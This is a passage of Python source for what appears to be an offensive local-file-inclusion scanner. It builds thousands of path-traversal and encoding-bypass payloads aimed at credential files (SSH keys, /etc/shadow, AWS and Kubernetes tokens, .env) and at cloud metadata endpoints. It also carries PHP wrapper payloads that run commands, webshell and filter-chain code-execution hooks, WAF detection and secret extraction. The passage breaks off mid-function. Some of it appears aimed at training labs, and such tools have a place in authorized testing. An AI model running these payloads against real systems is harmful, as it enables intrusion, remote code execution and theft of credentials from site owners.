                result['content_snippet'] = ResponseAnalyzer.extract_content_snippet(decoded)

        secrets = SecretExtractor.extract(normalized)
        if secrets:
            result['details']['secrets'] = secrets
            indicators.append({'pattern': 'secret_disclosure', 'type': 'SECRETS', 'confidence': 0.95})
            result['indicators_found'].append({'pattern': 'secret_disclosure', 'type': 'SECRETS', 'confidence': 0.95})
            if not result['content_snippet']:
                first_type = next(iter(secrets))
                result['content_snippet'] = f"{first_type}: {secrets[first_type][0][:80]}"

        php_errors = ResponseAnalyzer.analyze_php_errors(normalized)
        if php_errors:
            result['details']['php_errors'] = php_errors
            if 'exposed_path' in php_errors:
                indicators.append({'pattern': 'path_disclosure', 'type': 'PATH_DISCLOSURE', 'confidence': 0.85})
                result['indicators_found'].append({'pattern': 'path_disclosure', 'type': 'PATH_DISCLOSURE', 'confidence': 0.85})

        if status_code in (500, 502, 503) and "CSISO2022KR" in payload:
            indicators.append({'pattern': 'cnext_crash', 'type': 'CVE-2024-2961', 'confidence': 0.7})
            result['indicators_found'].append({'pattern': 'cnext_crash', 'type': 'CVE-2024-2961', 'confidence': 0.7})
            result['details']['cnext_suspected'] = True
            if not result['content_snippet']:
                result['content_snippet'] = f"HTTP {status_code} (possible PHP-FPM crash via CNEXT)"

        if target:
            sig = ResponseAnalyzer.has_file_signature(normalized, target)
            result['has_signature'] = sig
            if sig is True:
                indicators.append({'pattern': 'file_signature', 'type': 'LFI', 'confidence': 0.95})
                result['indicators_found'].append({'pattern': 'file_signature', 'type': 'LFI', 'confidence': 0.95})

        if baseline:
            baseline_len = baseline.get('length', 0)
            current_len = len(normalized)
            if baseline_len > 0:
                ratio = current_len / baseline_len
                if ratio > 1.2 or ratio < 0.8:
                    result['is_baseline_deviation'] = True
                    indicators.append({'pattern': 'length_deviation', 'type': 'LFI', 'confidence': 0.6})
                    result['indicators_found'].append({'pattern': 'length_deviation', 'type': 'LFI', 'confidence': 0.6})

        if indicators:
            combined_conf = ResponseAnalyzer.combine_confidence(indicators)
            result['confidence'] = combined_conf
            primary = max(indicators, key=lambda x: x['confidence'])
            result['vulnerability_type'] = primary['type']

        if not result['content_snippet']:
            result['content_snippet'] = ResponseAnalyzer.extract_content_snippet(normalized)

        if response_headers:
            result['details']['interesting_headers'] = {}
            for header in ['Server', 'X-Powered-By', 'Set-Cookie']:
                if header in response_headers:
                    result['details']['interesting_headers'][header] = response_headers[header]

        return result


@dataclass
class Finding:
    payload: str
    vuln_type: str
    confidence: float
    details: Dict = None
    url: str = ""
    content_snippet: str = ""
    verified: bool = False
    def __post_init__(self):
        if self.details is None:
            self.details = {}


class PayloadGenerator:
    TRAVERSALS = [ "../", "..\\", "..//", "....//", "....///", "..;/", "..%2f", "..%5c", "%2e%2e/", "%2e%2e%2f", "..%252f", "..%c0%af", "..%c1%9c", "%252e%252e%252f", "..%00/", "..\x00/", "....\\/", "..%5c..%5c", "..%255c", "%252e%252e%255c", "..%c0%ae%c0%ae/", "..%c0%ae%c0%ae%c0%af", "..%ef%bc%8f", "%ef%bc%8f%ef%bc%8f", "..%252f%252e%252e%252f", "....//....//....//....//", "....\\/....\\/....\\/....\\/", "..%252f..%252f..%252f..%252f", "%252e%252e%252f%252e%252e%252f%252e%252e%252f", "..././", "..%2f..%2f..%2f", "..%c0%2f", "..%c0%5c", "%c0%ae%c0%ae%c0%af", "/%2e%2e%2f%2e%2e%2f%2e%2e%2f", "/%252e%252e%252f%252e%252e%252f", "....//....//....//....//....//....//", "..%252f..%252f..%252f..%252f..%252f..%252f", "%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f", ]

    FILE_TARGETS = [ "/etc/passwd", "/etc/hosts", "/etc/hostname", "/etc/issue", "/etc/shadow", "/etc/group", "/proc/self/environ", "/proc/self/cmdline", "/proc/self/status", "/proc/self/fd/0", "/proc/self/fd/1", "/proc/self/fd/2", "/proc/version", "/proc/cpuinfo", "/proc/meminfo", "/var/log/apache2/access.log", "/var/log/apache2/error.log", "/var/log/nginx/access.log", "/var/log/nginx/error.log", "/var/log/httpd/access_log", "/var/log/httpd/error_log", "/var/log/syslog", "/var/log/messages", "/var/log/auth.log", "/home/carlos/secret", "/home/carlos/.bash_history", "/home/carlos/.ssh/id_rsa", "/root/.ssh/id_rsa", "/var/www/html/index.php", "/var/www/index.php", "/var/www/html/wp-config.php", "C:/Windows/win.ini", "C:/Windows/system.ini", "C:/Windows/System32/drivers/etc/hosts", "C:/xampp/apache/logs/access.log", "C:/xampp/apache/logs/error.log", "C:/wamp/logs/access.log", "C:/wamp/logs/error.log", "C:/Program Files/Apache Group/Apache2/logs/access.log", "/etc/apache2/apache2.conf", "/etc/nginx/nginx.conf", "/etc/httpd/conf/httpd.conf", "/etc/mysql/my.cnf", "/etc/php/7.4/apache2/php.ini", "/etc/php/8.1/cli/php.ini", "/etc/php/8.2/fpm/php.ini", "/var/www/html/.htaccess", "/var/www/.htaccess", "/etc/apache2/sites-available/000-default.conf", "/etc/apache2/sites-enabled/000-default.conf", "/home/carlos/.bashrc", "/home/carlos/.profile", "/root/.bash_history", "/root/.bashrc", ".env", "/var/www/html/.env", "/var/www/.env", "/app/.env", "/srv/app/.env", "/opt/app/.env", "/var/www/html/config.php", "/var/www/html/configuration.php", "/var/www/html/settings.php", "/var/www/html/config/database.php", "/var/www/html/config/app.php", "/var/www/html/wp-config.php.bak", "/var/www/html/.git/config", "/var/www/html/.git/HEAD", "/var/www/html/composer.json", "/var/www/html/package.json", "/var/www/html/.aws/credentials", "/root/.aws/credentials", "/home/user/.aws/credentials", "/root/.ssh/id_ed25519", "/root/.ssh/id_ecdsa", "/etc/ssh/ssh_host_rsa_key", "/etc/ssh/ssh_host_ed25519_key", "/proc/self/maps", "/proc/self/mountinfo", "/proc/self/cgroup", "/proc/net/tcp", "/proc/net/arp", "/etc/resolv.conf", "/etc/crontab", "/var/spool/cron/crontabs/root", "/var/spool/cron/root", "/etc/kubernetes/admin.conf", "/run/secrets/kubernetes.io/serviceaccount/token", "/var/run/secrets/kubernetes.io/serviceaccount/token", ]

    CLOUD_METADATA_PAYLOADS = [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin",
        "http://169.254.169.254/latest/user-data",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        "http://metadata.google.internal/computeMetadata/v1/?recursive=true&alt=json",
        "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
    ]

    FILTER_CHAINS = [ "convert.base64-encode", "convert.base64-decode", "string.rot13", "string.toupper", "string.tolower", "string.strip_tags", "convert.iconv.utf-8.utf-16", "convert.iconv.utf-16.utf-8", "convert.iconv.UTF8.CSISO2022KR", "convert.iconv.CSISO2022KR.UTF8", "convert.quoted-printable-encode", "convert.quoted-printable-decode", "zlib.deflate", "zlib.inflate", "bzip2.compress", "bzip2.decompress", "convert.iconv.ISO-8859-1.UTF-8", "convert.iconv.UTF-8.ISO-8859-1", "string.rot13|convert.base64-encode", "convert.base64-encode|convert.base64-decode", "convert.iconv.utf-8.utf-16|convert.base64-encode", "convert.iconv.utf-16.utf-8|convert.base64-decode", "zlib.deflate|convert.base64-encode", "convert.iconv.utf-8.utf-16|convert.iconv.utf-16.utf-8", "string.rot13|convert.iconv.utf-8.utf-16", ]

    WRAPPER_PAYLOADS = [ "php://filter/{FILTER}/resource={PATH}", "php://filter/{FILTER}/resource=php://temp", "file://{PATH}", "data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==", "data://text/plain,<?php phpinfo();?>", "expect://id", "phar://{PATH}", "zip://{PATH}%23test", "compress.zlib://{PATH}", "compress.bzip2://{PATH}", "php://input", "php://filter/convert.base64-encode/resource={PATH}", "php://filter/string.rot13/resource={PATH}", "php://filter/convert.iconv.utf-8.utf-16/resource={PATH}", "php://filter/zlib.deflate/convert.base64-encode/resource={PATH}", ]

    NULL_BYTE_VARIANTS = [ "%00", "\x00", ";", "?", "&", "#", "%00.jpg", "%00.php", "%00.html", "%2500", " %00", ";%00", "?%00", "&%00", ]

    EXTENSION_BYPASS_METHODS = [ "%00", "\x00", "%2500", ";", "?", "&", "#", " %00", ";%00", "?%00", "/." * 100, "/././././././././././././././././././././././././././././././.", "%00.png", "%00.html", "%00.php", "%00.jpg", "%00.txt", "%00%00", "%2500.png", "%2500.html", "%252e%252e%252f", "....//....//....//....//", "..//..//..//..//", "..././..././..././", ]

    COMMON_EXTENSIONS = [ ".php", ".html", ".inc", ".jpg", ".jpeg", ".png", ".gif", ".txt", ".xml", ".json", ".pdf", ".doc", ".tmp", ".bak", ".php5", ".phtml", ".phar", ".shtml", ".asp", ".aspx" ]

    def __init__(self, custom_files: Optional[List[str]] = None, target_dir: Optional[str] = None,
                 intensity: str = "normal", smart_mode: bool = False, doc_root: Optional[str] = None,
                 cve_payloads: Optional[List[str]] = None, enable_filter_chain: bool = True,
                 rce_command: str = "id", oob_payloads: Optional[List[str]] = None,
                 session_id: Optional[str] = None, filter_chain_generator: Optional[PHPFilterChainGenerator] = None):
        self.custom_files = custom_files
        self.target_dir = target_dir
        self.intensity = intensity
        self.smart_mode = smart_mode
        self.doc_root = doc_root
        self.cve_payloads = cve_payloads or []
        self.enable_filter_chain = enable_filter_chain
        self.rce_command = rce_command
        self.oob_payloads = oob_payloads or []
        self.session_id = session_id
        self.filter_chain_generator = filter_chain_generator

    def generate_path_variants(self, file_path: str) -> List[str]:
        variants = set()
        clean = file_path.lstrip('/')
        variants.add(file_path)
        variants.add(clean)
        for i in range(1, 8):
            variants.add(("../" * i) + file_path)
            variants.add(("../" * i) + clean)
        for i in [10, 15, 20]:
            if self.intensity == "aggressive":
                variants.add(("../" * i) + file_path)
        web_roots = [ "/var/www/html/", "/var/www/", "/var/www/images/", "/var/www/upload/", "/usr/local/apache2/htdocs/", "/opt/lampp/htdocs/", "/srv/http/", "/usr/share/nginx/html/", ]
        for root in web_roots:
            variants.add(root + file_path)
            variants.add(root + "../../.." + file_path)
            variants.add(root + "../../../.." + file_path)
        variants.add(f"....//....//....//....//{file_path}")
        variants.add(f"....\\/....\\/....\\/....\\/{file_path}")
        variants.add(f"..%2f..%2f..%2f..%2f{clean}")
        variants.add(f"..%5c..%5c..%5c..%5c{clean}")
        variants.add(f"....//....//....//....//....//....//{file_path}")
        if self.intensity == "aggressive":
            for overlong in ["..%c0%ae%c0%ae/", "..%c0%ae%c0%ae%c0%af", "%c0%ae%c0%ae%c0%af"]:
                variants.add(overlong + file_path)
                variants.add(overlong + clean)
            variants.add(f"..././..././..././{file_path}")
            variants.add(f"..//..//..//..//..//{file_path}")
        return list(variants)

    def generate_double_encoding_variants(self, file_path: str) -> List[str]:
        variants = set()
        clean = file_path.lstrip('/')
        variants.add(f"..%252f..%252f..%252f..%252f{clean}")
        variants.add(f"..%252f..%252f..%252f..%252f..%252f{clean}")
        variants.add(f"%252e%252e%252f%252e%252e%252f%252e%252e%252f{clean}")
        variants.add(f"%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f{clean}")
        variants.add(f"..%255c..%255c..%255c..%255c{clean}")
        variants.add(f"%252e%252e%255c%252e%252e%255c{clean}")
        variants.add(f"%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f{clean}")
        if self.intensity == "aggressive":
            for i in range(1, 6):
                pre = "..%252f" * i
                variants.add(pre + clean)
            variants.add("%25%32%65%25%32%65%25%32%66" + clean)
            variants.add("%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66" + clean)
        encoded_path = urllib.parse.quote(file_path)
        variants.add(f"..%252f..%252f..%252f..%252f{encoded_path}")
        variants.add(f"%252e%252e%252f%252e%252e%252f%252e%252e%252f{encoded_path}")
        return list(variants)

    def generate_filter_chains(self) -> List[str]:
        chains = []
        for r in range(1, 3):
            for combo in itertools.permutations(self.FILTER_CHAINS[:15], r):
                chains.append("|".join(combo))
        return chains

    def generate_null_byte_bypasses(self, file_path: str) -> List[str]:
        variants = set()
        clean_path = file_path.lstrip('/')
        for null in ["%00", "\x00", "%2500"]:
            variants.add(f"{clean_path}{null}")
            variants.add(f"....//....//....//....//{clean_path}{null}")
            variants.add(f"..%2f..%2f..%2f..%2f{clean_path}{null}")
            variants.add(f"..%252f..%252f..%252f..%252f{clean_path}{null}")
            variants.add(f"..%c0%af..%c0%af..%c0%af{clean_path}{null}")
        for null in ["%00", "\x00"]:
            for ext in self.COMMON_EXTENSIONS[:10]:
                variants.add(f"{clean_path}{null}{ext}")
                variants.add(f"....//....//....//....//{clean_path}{null}{ext}")
                variants.add(f"..%2f..%2f..%2f..%2f{clean_path}{null}{ext}")
                variants.add(f"..%252f..%252f..%252f..%252f{clean_path}{null}{ext}")
                variants.add(f"../../../{clean_path}{null}{ext}")
                variants.add(f"..%2f..%2f..%2f{clean_path}{null}{ext}")
                variants.add(f"..%252f..%252f..%252f{clean_path}{null}{ext}")
                variants.add(f"....//....//....//....//{clean_path}{null}{ext}")
        for sep in ["?", "&", "#"]:
            variants.add(f"{clean_path}{sep}")
            for ext in self.COMMON_EXTENSIONS[:5]:
                variants.add(f"{clean_path}{sep}{ext}")
                variants.add(f"../../../{clean_path}{sep}{ext}")
                variants.add(f"..%252f..%252f..%252f{clean_path}{sep}{ext}")
        for sep in [";", ";/"]:
            variants.add(f"{clean_path}{sep}")
            variants.add(f"../../../{clean_path}{sep}")
            variants.add(f"....//....//....//....//{clean_path}{sep}")
        if self.intensity == "aggressive":
            long_path = "/." * 100
            variants.add(f"{clean_path}{long_path}")
            variants.add(f"../../../{clean_path}{long_path}")
            variants.add(f"{clean_path}...........................................................................")
            variants.add(f"../../../{clean_path}...........................................................................")
            for null in ["%00", "%2500"]:
                for ext in [".php", ".html", ".jpg", ".png", ".gif", ".txt", ".inc"]:
                    variants.add(f"..%252f..%252f..%252f..%252f{clean_path}{null}{ext}")
                    variants.add(f"%252e%252e%252f%252e%252e%252f%252e%252e%252f{clean_path}{null}{ext}")
        return list(variants)

    def generate_extension_stripping_bypasses(self, file_path: str) -> List[str]:
        variants = set()
        clean_path = file_path.lstrip('/')
        path_no_ext = clean_path.rsplit('.', 1)[0] if '.' in clean_path else clean_path
        bypass_patterns = [ f"{path_no_ext}%00", f"{path_no_ext}%00.php", f"{path_no_ext}%00.html", f"{path_no_ext}%00.jpg", f"{path_no_ext}%00.png", f"{path_no_ext}%00.txt", f"{path_no_ext}%00.inc", f"{path_no_ext}.php%00", f"{path_no_ext}.php%00.png", f"{path_no_ext}.php%00.jpg", f"{path_no_ext}.php%00.html", f"{path_no_ext}.php%00.txt", f"{path_no_ext}.php/.", f"{path_no_ext}.php%00.", f"{path_no_ext}.php%00.pdf", f"{path_no_ext}%2ephp", f"{path_no_ext}.pHp", f"{path_no_ext}.PHP", f"{path_no_ext}.PhP", f"{path_no_ext}.phtml", f"{path_no_ext}.pHP", f"{path_no_ext}.Php", f"{path_no_ext}.phP", f"php://filter/convert.base64-encode/resource={clean_path}", f"php://filter/string.rot13/resource={clean_path}", f"php://filter/convert.iconv.utf-8.utf-16/resource={clean_path}", f"{clean_path}/.", f"{clean_path}/./.", f"{clean_path}/././.", f"{path_no_ext}%00.jpg%00", f"{path_no_ext}%00.png%00", f"{path_no_ext}%00.php%00", ]
        variants.update(bypass_patterns)
        for pattern in bypass_patterns[:20]:
            variants.add(f"../../../{pattern}")
            variants.add(f"....//....//....//....//{pattern}")
            variants.add(f"..%252f..%252f..%252f..%252f{pattern}")
            variants.add(f"..%2f..%2f..%2f..%2f{pattern}")
            if self.intensity == "aggressive":
                variants.add(f"%252e%252e%252f%252e%252e%252f%252e%252e%252f{pattern}")
                variants.add(f"..%c0%af..%c0%af..%c0%af{pattern}")
        return list(variants)

    def generate_specific_lab_bypasses(self) -> List[str]:
        payloads = set()
        for target in ["/etc/passwd", "/etc/hosts", "/etc/hostname", "/etc/issue"]:
            clean = target.lstrip('/')
            payloads.add(f"../../../{clean}%00.png")
            payloads.add(f"../../../{clean}%00.jpg")
            payloads.add(f"../../../{clean}%00.php")
            payloads.add(f"../../../{clean}%00.html")
            payloads.add(f"../../../{clean}%00.txt")
            payloads.add(f"....//....//....//....//{clean}%00.png")
            payloads.add(f"....//....//....//....//{clean}%00.jpg")
            payloads.add(f"..%2f..%2f..%2f{clean}%00.png")
            payloads.add(f"..%2f..%2f..%2f{clean}%00.jpg")
            payloads.add(f"..%252f..%252f..%252f{clean}%2500.png")
            payloads.add(f"..%252f..%252f..%252f{clean}%2500.jpg")
            payloads.add(f"{clean}%00.html")
            payloads.add(f"{clean}%00.png")
            payloads.add(f"{clean}.php%00.png")
            payloads.add(f"{clean}.php%00.jpg")
            payloads.add(f"{clean}%00.jpg")
            payloads.add(f"{clean}%00.txt")
            payloads.add(f"..%252f..%252f..%252f..%252f{clean}%00.png")
            payloads.add(f"..%252f..%252f..%252f..%252f{clean}%00.jpg")
            payloads.add(f"%252e%252e%252f%252e%252e%252f%252e%252e%252f{clean}%00.png")
            payloads.add(f"%252e%252e%252f%252e%252e%252f%252e%252e%252f{clean}%00.jpg")
            payloads.add(f"../../../{clean}%00")
            payloads.add(f"../../../{clean}%2500")
            payloads.add(f"../../../{clean}%00.")
            payloads.add(f"../../../{clean}%00..")
            payloads.add(f"../../../{clean}%00%00")
            payloads.add(f"../../../{clean}.php%00.png")
            payloads.add(f"../../../{clean}.php%00.jpg")
            payloads.add(f"..%252f..%252f..%252f{clean}.php%00.png")
            payloads.add(f"../../../{clean}?.png")
            payloads.add(f"../../../{clean}?.jpg")
            payloads.add(f"../../../{clean}?.html")
            payloads.add(f"../../../{clean}#.png")
            payloads.add(f"../../../{clean}#.jpg")
            payloads.add(f"../../../{clean};.png")
            payloads.add(f"../../../{clean};.jpg")
            payloads.add(f"../../../{clean};")
        for target in self.FILE_TARGETS[:5]:
            clean = target.lstrip('/')
            payloads.add(f"/var/www/images/../../../..{target}")
            payloads.add(f"/var/www/images/../../../../../..{target}")
            payloads.add(f"/var/www/html/../../../..{target}")
            payloads.add(f"/var/www/html/../../../../../..{target}")
            payloads.add(f"/images/../../../..{target}")
            payloads.add(f"/static/../../../..{target}")
            payloads.add(f"/uploads/../../../..{target}")
            payloads.add(f"/assets/../../../..{target}")
            payloads.add(f"/css/../../../..{target}")
            payloads.add(f"/js/../../../..{target}")
            payloads.add(f"/img/../../../..{target}")
        for target in self.FILE_TARGETS[:8]:
            payloads.add(target)
            payloads.add(f"file://{target}")
        payloads.add("php://filter/convert.base64-encode/resource=/etc/passwd")
        payloads.add("php://filter/string.rot13/resource=/etc/passwd")
        payloads.add("php://filter/convert.iconv.utf-8.utf-16/resource=/etc/passwd")
        payloads.add("php://filter/zlib.deflate/convert.base64-encode/resource=/etc/passwd")
        payloads.add("php://filter/convert.base64-encode/resource=../../../etc/passwd")
        payloads.add("php://filter/string.rot13/resource=../../../etc/passwd")
        payloads.add("data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==")
        payloads.add("data://text/plain,<?php phpinfo();?>")
        payloads.add("data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==")
        if self.intensity == "aggressive":
            for target in self.FILE_TARGETS[:5]:
                clean = target.lstrip('/')
                payloads.add(f"....//....//....//....//....//....//{clean}%00.png")
                payloads.add(f"..%252f..%252f..%252f..%252f..%252f{clean}%00.png")
                payloads.add(f"..%c0%af..%c0%af..%c0%af..%c0%af{clean}%00.png")
                payloads.add(f"..%c0%ae%c0%ae%c0%af{clean}%00.png")
                payloads.add(f"%c0%ae%c0%ae%c0%af{clean}%00.png")
                payloads.add(f"..%ef%bc%8f..%ef%bc%8f..%ef%bc%8f{clean}%00.png")
        return list(payloads)

    def generate_filter_chain_payloads(self) -> List[str]:
        if not self.enable_filter_chain or not self.filter_chain_generator:
            return []
        payloads = []
        gen = self.filter_chain_generator
        if not gen.is_available():
            return []
        try:
            p = gen.build_shell_payload(self.rce_command)
            if p:
                payloads.append(p)
        except Exception:
            pass
        try:
            p = gen.build_webshell_payload()
            if p:
                payloads.append(p)
        except Exception:
            pass
        return payloads

    def generate(self) -> Generator[str, None, None]:
        for p in self.cve_payloads:
            yield p

        for p in self.oob_payloads:
            yield p

        for p in self.generate_filter_chain_payloads():
            yield p

        for p in self.CLOUD_METADATA_PAYLOADS:
            yield p

        file_targets = self.custom_files if self.custom_files else self.FILE_TARGETS
        if self.target_dir:
            file_targets = [self.target_dir] + list(file_targets)

        for target in file_targets[:15]:
            yield target
            yield f"../../../{target.lstrip('/')}"
            yield f"php://filter/convert.base64-encode/resource={target}"

        yield from self.generate_specific_lab_bypasses()

        for target in file_targets:
            yield from self.generate_null_byte_bypasses(target)

        if self.intensity in ["aggressive", "normal"]:
            for target in file_targets:
                yield from self.generate_extension_stripping_bypasses(target)

        for target in file_targets:
            yield target
            yield f"....//....//....//....//{target}"
            yield f"..%252f..%252f..%252f..%252f{target}"
            yield f"%252e%252e%252f%252e%252e%252f%252e%252e%252f{target}"
            yield f"..%2f..%2f..%2f..%2f{target}"

        filter_chains = self.generate_filter_chains()
        if self.intensity == "light":
            filter_chains = filter_chains[:5]
        elif self.intensity == "normal":
            filter_chains = filter_chains[:15]

        for target in file_targets:
            path_variants = self.generate_path_variants(target)
            double_encoded = self.generate_double_encoding_variants(target)
            all_paths = set(path_variants + double_encoded)
            for path in all_paths:
                yield path
                yield urllib.parse.quote(path, safe='%')
                if self.intensity in ["aggressive", "normal"]:
                    yield urllib.parse.quote(urllib.parse.quote(path, safe='%'), safe='%')
                for null in self.NULL_BYTE_VARIANTS:
                    if self.intensity == "aggressive" or null in ["%00", "\x00", "%2500"]:
                        yield f"{path}{null}"
                        yield f"{urllib.parse.quote(path, safe='%')}{null}"
                if self.intensity == "aggressive":
                    for ext in [".", "./", ".php", ".html", ".jpg", ".txt", ".png", ".gif"]:
                        yield f"{path}{ext}"
                        yield f"{urllib.parse.quote(path, safe='%')}{ext}"
                for wrapper in self.WRAPPER_PAYLOADS:
                    if "{PATH}" in wrapper and "{FILTER}" in wrapper:
                        for chain in filter_chains[:5]:
                            yield wrapper.replace("{FILTER}", chain).replace("{PATH}", path)
                    elif "{PATH}" in wrapper:
                        yield wrapper.replace("{PATH}", path)
                    else:
                        yield wrapper
        if self.intensity == "aggressive":
            for target in file_targets:
                yield f"..%ef%bc%8f..%ef%bc%8f..%ef%bc%8f{target}"
                yield f"%ef%bc%8f%ef%bc%8f%ef%bc%8f{target}"
                yield f"..%c0%ae%c0%ae%c0%af{target}"
                yield f"%c0%ae%c0%ae%c0%af{target}"
                yield f"..%c0%af..%c0%af..%c0%af{target}"
                yield f"..%c0%2f..%c0%2f..%c0%2f{target}"
                clean = target.lstrip('/')
                yield f"..././..././..././{clean}"
                yield f"..//..//..//..//..//{clean}"
                yield f"....//....//....//....//....//....//{clean}"
                yield f"%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f{clean}"


class WAFDetector:
    @staticmethod
    def detect(responses: List[requests.Response]) -> bool:
        if not responses:
            return False
        blocked = 0
        for r in responses:
            if r.status_code in (403, 406, 429, 503):
                blocked += 1
            elif "cloudflare" in r.text.lower() or "incapsula" in r.text.lower() or "akamai" in r.text.lower():
                blocked += 1
        return blocked >= max(1, len(responses) // 3)


class ParameterCrawler:
    COMMON_PARAMS = [
        "page", "file", "include", "path", "doc", "view", "template",
        "load", "read", "url", "src", "lang", "content", "layout",
        "module", "action", "name", "site", "folder", "conf",
        "filepath", "filename", "resource", "target", "show", "display",
    ]
    LINK_PATTERNS = [
        re.compile(r'<a[^>]+href=["\']([^"\']+)["\']', re.IGNORECASE),
        re.compile(r'<link[^>]+href=["\']([^"\']+)["\']', re.IGNORECASE),
        re.compile(r'<script[^>]+src=["\']([^"\']+)["\']', re.IGNORECASE),
        re.compile(r'<iframe[^>]+src=["\']([^"\']+)["\']', re.IGNORECASE),
        re.compile(r'<form[^>]+action=["\']([^"\']+)["\']', re.IGNORECASE),
        re.compile(r'["\']([^"\']*\?[^"\']+)["\']'),
    ]
    PARAM_PATTERN = re.compile(r'[?&]([a-zA-Z_][a-zA-Z0-9_]*)=')
    JS_ENDPOINT = re.compile(r'["\']([/][a-zA-Z0-9_\-/.]*\?[^"\']+)["\']')

    @staticmethod
    def crawl(base_url: str, client: HTTPClient, max_pages: int = 25,
              max_depth: int = 2, verbose: bool = False) -> List[str]:
        found: Set[str] = set()
        seen_urls: Set[str] = set()
        base_host = urlparse(base_url).netloc
        queue: List[Tuple[str, int]] = [(base_url, 0)]
        pages_fetched = 0

        while queue and pages_fetched < max_pages:
            current_url, depth = queue.pop(0)
            normalized = current_url.split("#")[0]
            if normalized in seen_urls or not normalized.startswith(("http://", "https://")):
                continue
            seen_urls.add(normalized)

            try:
                r = client.get(normalized)
                if not r:
                    continue
                pages_fetched += 1
                if verbose:
                    print(f"\033[90m[*] Crawled: {normalized}\033[0m")

                for m in ParameterCrawler.PARAM_PATTERN.finditer(r.text):
                    found.add(m.group(1))
                for pat in ParameterCrawler.JS_ENDPOINT.findall(r.text):
                    for m in ParameterCrawler.PARAM_PATTERN.finditer(pat):
                        found.add(m.group(1))

                if depth >= max_depth:
                    continue

                links = set()
                for pat in ParameterCrawler.LINK_PATTERNS:
                    for m in pat.findall(r.text):
                        try:
                            link = urljoin(normalized, m)
                            parsed = urlparse(link)
                            if parsed.netloc == base_host:
                                links.add(link)
                        except Exception:
                            pass
                for link in links:
                    if link not in seen_urls:
                        queue.append((link, depth + 1))
            except Exception:
                continue

        if verbose:
            print(f"\033[90m[*] Crawl fetched {pages_fetched} pages, "
                  f"found {len(found)} params\033[0m")

        return list(found) if found else ParameterCrawler.COMMON_PARAMS


class SourceCodeAnalyzer:
    INCLUDE_PATTERNS = [
        r'include\s*\(?\s*[\'"]([^\'"]+)[\'"]',
        r'require\s*\(?\s*[\'"]([^\'"]+)[\'"]',
        r'include_once\s*\(?\s*[\'"]([^\'"]+)[\'"]',
        r'require_once\s*\(?\s*[\'"]([^\'"]+)[\'"]',
    ]
    SECRET_PATTERNS = [
        r'(?:password|passwd|pwd)\s*[=:]\s*[\'"]([^\'"]+)',
        r'(?:api[_-]?key|apikey)\s*[=:]\s*[\'"]([^\'"]+)',
        r'(?:secret|token)\s*[=:]\s*[\'"]([^\'"]+)',
    ]

    @staticmethod
    def analyze(php_code: str) -> Dict:
        result = {"includes": [], "secrets": []}
        for pat in SourceCodeAnalyzer.INCLUDE_PATTERNS:
            for m in re.findall(pat, php_code, re.IGNORECASE):
                if m not in result["includes"]:
                    result["includes"].append(m)
        for pat in SourceCodeAnalyzer.SECRET_PATTERNS:
            for m in re.findall(pat, php_code, re.IGNORECASE):
                if m not in result["secrets"]:
                    result["secrets"].append(m)
        return result


class ProgressAnimator(threading.Thread):
    def __init__(self, scanner):
        super().__init__(daemon=True)
        self.scanner = scanner
        self.running = True
    def run(self):
        spinner = it.cycle(["|", "/", "-", "\\"])
        while self.running:
            with self.scanner.lock:
                print(f"\r[{next(spinner)}] Tested: {self.scanner.tested} | Findings: {len(self.scanner.findings)} | Active Workers: {self.scanner.active_workers}", end="", flush=True)
            time.sleep(0.1)


class LFIScanner:
    def __init__(self, client: HTTPClient, delay: float = 0.05, threads: int = 10, method: str = "GET",
                 post_data: Dict = None, target_files: Optional[List[str]] = None, target_dir: Optional[str] = None,
                 intensity: str = "normal", output_file: Optional[str] = None, verbose: bool = False,
                 smart_mode: bool = False, no_validation: bool = False,
                 oob_client: Optional[OOBClient] = None,
                 enable_filter_chain: bool = True, rce_command: str = "id",
                 session_id: Optional[str] = None,
                 analyze_secrets: bool = True,
                 filter_chain_generator: Optional[PHPFilterChainGenerator] = None,
                 waf_bypass: bool = True,
                 crawl: bool = False):
        self.client = client
        self.delay = delay
        self.threads = threads
        self.method = method.upper()
        self.post_data = post_data or {}
        self.stop = False
        self.findings: List[Finding] = []
        self.tested = 0
        self.active_workers = 0
        self.start_time = time.time()
        self.lock = threading.Lock()
        self.target_files = target_files
        self.target_dir = target_dir
        self.intensity = intensity
        self.output_file = output_file
        self.verbose = verbose
        self.smart_mode = smart_mode
        self.no_validation = no_validation
        self.discovered_paths = set()
        self.doc_root = None
        self.baseline = None
        self.detected_php_version: Optional[str] = None
        self.detected_glibc_version: Optional[str] = None
        self.cve_payloads: List[str] = []
        self.oob_client = oob_client
        self.oob_payloads: List[str] = []
        self.enable_filter_chain = enable_filter_chain
        self.rce_command = rce_command
        self.session_id = session_id
        self.analyze_secrets = analyze_secrets
        self.rce_confirmed = False
        self.filter_chain_generator = filter_chain_generator or PHPFilterChainGenerator()
        self.waf_bypass = waf_bypass
        self.crawl = crawl
        self.waf_detected = False
        signal.signal(signal.SIGINT, self._handle_stop)

    def _handle_stop(self, *_):
        print("\n\033[93m[!] Stopping scan...\033[0m")
        self.stop = True

    def save_results(self):
        if not self.output_file:
            return
        try:
            results = {'scan_info': {'total_tested': self.tested, 'duration': time.time() - self.start_time,
                                     'findings_count': len(self.findings),
                                     'detected_php_version': self.detected_php_version,
                                     'detected_glibc_version': self.detected_glibc_version,
                                     'cve_payloads_used': len(self.cve_payloads),
                                     'rce_confirmed': self.rce_confirmed,
                                     'waf_detected': self.waf_detected},
                       'findings': []}
            for finding in self.findings:
                results['findings'].append({
                    'type': finding.vuln_type,
                    'confidence': finding.confidence,
                    'payload': finding.payload,
                    'url': finding.url,
                    'details': finding.details,
                    'content_snippet': finding.content_snippet,
                    'verified': finding.verified
